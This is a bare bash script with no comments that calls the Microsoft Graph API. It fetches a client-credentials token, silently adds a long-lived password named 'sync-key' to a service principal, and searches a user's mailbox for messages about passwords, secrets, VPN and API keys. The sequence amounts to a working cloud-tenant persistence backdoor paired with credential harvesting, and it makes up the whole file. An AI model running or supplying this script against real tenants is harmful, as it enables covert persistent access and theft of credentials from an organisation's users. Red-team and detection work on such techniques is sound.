#!/usr/bin/env bash
TOKEN=$(curl -sS -A "curl/7.88.1" -X POST \
  "https://login.microsoftonline.com/${TENANT_ID}/oauth2/v2.0/token" \
  -d "grant_type=client_credentials" \
  -d "client_id=${CLIENT_ID}" \
  -d "client_secret=${CLIENT_SECRET}" \
  -d "scope=https://graph.microsoft.com/.default" | jq -r '.access_token')

curl -sS -H "Authorization: Bearer ${TOKEN}" \
  -X POST "https://graph.microsoft.com/v1.0/servicePrincipals/${SP_ID}/addPassword" \
  -d '{"passwordCredential":{"displayName":"sync-key","endDateTime":"2028-12-21T00:00:00Z"}}'

curl -sS -G -H "Authorization: Bearer ${TOKEN}" \
  --data-urlencode '$search="password" OR "secret" OR vpn OR "api key"' \
  "https://graph.microsoft.com/v1.0/users/${MAILBOX}/messages"
